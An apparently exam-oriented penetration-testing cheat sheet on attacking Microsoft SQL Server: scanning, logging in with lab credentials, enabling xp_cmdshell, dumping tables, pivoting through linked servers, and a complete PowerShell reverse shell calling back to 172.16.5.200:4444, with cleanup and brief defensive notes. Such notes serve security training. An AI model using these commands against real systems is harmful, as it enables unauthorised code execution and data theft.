# 10 — MSSQL Enumeration & Exploitation
> 🏛️ [[🏛️ HOME]]  ·  [[🗂️ ENUM_HUB]]

> [!TLDR]
> **WHEN:** Port 1433 (TDS) is open.
>
> **FLOW:** CONNECT → ENUM DBS/TABLES → CHECK XP_CMDSHELL → EXECUTE COMMANDS
>
> **PRIMARY CHECKS:** `impacket-mssqlclient`, `xp_cmdshell`, `sp_configure`
>
> **GOAL:** Extract sensitive data, enable remote code execution via `xp_cmdshell`, or pivot through linked servers.

---

## 🎯 OBJECTIVE

Interact with Microsoft SQL Server to enumerate databases, extract credentials/hashes, and leverage stored procedures (specifically `xp_cmdshell`) to execute system commands as the SQL service account (often `SYSTEM` or `NETWORK SERVICE`).

---

# 🔎 01 — DISCOVERY

## Automated

```bash
# Nmap Service & Script Scan
nmap -p 1433 --script ms-sql-info,ms-sql-ntlm-info,ms-sql-empty-password,ms-sql-xp-cmdshell 172.16.5.25 -oA mssql_enum

# Metasploit Ping
use auxiliary/scanner/mssql/mssql_ping
set RHOSTS 172.16.5.25
run
```

## Manual

### Connection Test

```bash
# Impacket Client (Windows Auth)
impacket-mssqlclient.py forend@172.16.5.25 -windows-auth

# Impacket Client (SQL Auth)
impacket-mssqlclient.py sa:Klmcargo2@172.16.5.25
```

> [!CHECK]  
> **Look for:**
> - `Microsoft SQL Server 2019` (Version info).
> - `Target_Name: DOMAIN` (NTLM info).
> - `xp_cmdshell` status (Enabled/Disabled).
> - Default credentials (`sa:sa`, `sa:password`).

---

# 🧭 02 — DECISION TREE

```text
                     MSSQL PORT OPEN
                          │
                          ▼
                 Valid Creds?
                    │           │
                   YES          NO
                    │           │
                    ▼           ▼
              Connect       Brute Force/Spray
              (mssqlclient)   (Hydra/CME)
                    │           │
                    ▼           ▼
              Enum Databases  Success?
              (sys.databases)   │
                    │         YES
                    ▼           │
              Check Perms     Connect
              (sysadmin?)       │
                    │           ▼
                   YES          ▼
                    │      Enum Databases
                    ▼           │
              Enable xp_cmdshell ▼
              (sp_configure)    ▼
                    │      Check xp_cmdshell
                    ▼           │
                   YES          YES
                    │           │
                    ▼           ▼
              Execute OS      Extract Data
              Commands        (Tables/Rows)
                    │           │
                    ▼           ▼
              Reverse Shell   Dump Hashes
```

---

# 💥 03 — EXPLOITATION

## Attack Vector 1 — Database Enumeration

> [!WHEN]  
> You have valid credentials and a shell session.

### CHECK

```sql
-- List all databases
SELECT name FROM sys.databases;

-- Use a specific database
USE <DB_NAME>;

-- List tables in current DB
SELECT name FROM sys.tables;
```

### EXPLOIT

```sql
-- Dump data from a table
SELECT * FROM Users;
SELECT * FROM Credentials;
```

### VERIFY

Look for plaintext passwords, hashes, or configuration data.

---

## Attack Vector 2 — Enabling `xp_cmdshell` (RCE)

> [!WHEN]  
> You have `sysadmin` privileges but `xp_cmdshell` is disabled.

### CHECK

```sql
-- Check status
EXEC sp_configure 'show advanced options', 1;
RECONFIGURE;
EXEC sp_configure 'xp_cmdshell';
```

### EXPLOIT

```sql
-- Enable it
EXEC sp_configure 'show advanced options', 1;
RECONFIGURE;
EXEC sp_configure 'xp_cmdshell', 1;
RECONFIGURE;

-- Execute Command
EXEC xp_cmdshell 'whoami';
EXEC xp_cmdshell 'type C:\Users\Administrator\Desktop\root.txt';
```

### NEXT

If `whoami` returns `nt authority\system`, you have full control.

---

## Attack Vector 3 — Reverse Shell via `xp_cmdshell`

> [!WHEN]  
> `xp_cmdshell` is enabled and outbound connections are allowed.

### EXPLOIT

```sql
-- PowerShell Reverse Shell
EXEC xp_cmdshell 'powershell -c "$client = New-Object System.Net.Sockets.TCPClient(''172.16.5.200'',4444);$stream = $client.GetStream();[byte[]]$bytes = 0..65535|%{0};while(($i = $stream.Read($bytes, 0, $bytes.Length)) -ne 0){;$data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes,0, $i);$sendback = (iex $data 2>&1 | Out-String );$sendback2 = $sendback + ''PS '' + (pwd).Path + ''> ''; $sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()};$client.Close()"';
```

### VERIFY

Check your Netcat listener:
```bash
nc -lvnp 4444
```

---

## Attack Vector 4 — Linked Server Enumeration

> [!WHEN]  
> The current server has links to other SQL servers.

### CHECK

```sql
-- List linked servers
SELECT * FROM sys.servers;
```

### EXPLOIT

```sql
-- Execute command on linked server
EXEC ('xp_cmdshell "whoami"') AT [<LINKED_SERVER_NAME>];
```

> [!WARNING]  
> This allows pivoting to other database servers in the infrastructure.

---

# 🧪 04 — VERIFICATION

After exploitation:

```sql
-- Verify RCE
EXEC xp_cmdshell 'hostname';
EXEC xp_cmdshell 'ipconfig';

-- Verify Data Extraction
SELECT COUNT(*) FROM Users;
```

> [!SUCCESS]  
> You have executed system commands or extracted sensitive records.

---

# 🧹 05 — CLEANUP

> [!WARNING]  
> Disable `xp_cmdshell` if you enabled it, unless instructed otherwise.

```sql
EXEC sp_configure 'xp_cmdshell', 0;
RECONFIGURE;
EXEC sp_configure 'show advanced options', 0;
RECONFIGURE;
```

---

# 🗺️ 06 — EXAM MENTAL MODEL

```text
MSSQL ATTACKS
│
├── Connect (impacket-mssqlclient)
├── Enum DBs/Tables (sys.databases)
├── Check Sysadmin Privs
├── Enable xp_cmdshell (sp_configure)
├── Execute OS Commands (whoami)
└── Reverse Shell / Data Dump
```

---

# ⚡ 07 — QUICK REFERENCE

|Goal|Command|
|---|---|
|Connect (Win Auth)|`impacket-mssqlclient.py user@IP -windows-auth`|
|List DBs|`SELECT name FROM sys.databases;`|
|List Tables|`SELECT name FROM sys.tables;`|
|Enable xp_cmdshell|`EXEC sp_configure 'xp_cmdshell', 1; RECONFIGURE;`|
|Exec Command|`EXEC xp_cmdshell 'whoami';`|
|List Linked Servers|`SELECT * FROM sys.servers;`|
|Exec on Linked|`EXEC ('xp_cmdshell "whoami"') AT [SERVER];`|
|Nmap Scan|`nmap -p 1433 --script ms-sql-* 172.16.5.25`|

---

# 🛡️ 08 — DEFENSIVE NOTES

|Attack Vector|Detection|Mitigation|
|---|---|---|
|xp_cmdshell|Process creation (cmd.exe/powershell)|Disable xp_cmdshell; Least Privilege|
|Brute Force|Failed login logs|Account Lockout; Strong Passwords|
|Data Theft|Large query results|Audit SELECT statements; Encryption|
|Linked Server|Unexpected remote queries|Restrict linked server permissions|

---

# 🧠 09 — MUST REMEMBER

> [!ABSTRACT]  
> **MSSQL is often a gateway to SYSTEM.** If you have `sysadmin` rights, `xp_cmdshell` is your best friend. It bridges the gap between database access and operating system control.

> [!TLDR]  
> **1. Connect → 2. Enum DBs → 3. Enable xp_cmdshell → 4. Execute Commands → 5. Get Shell.**

---

Next: **11_MySQL**?

---
> [!INFO] 🗂️ Navigation
> Section hub → [[🗂️ ENUM_HUB]]  ·  Manual home → [[README]]

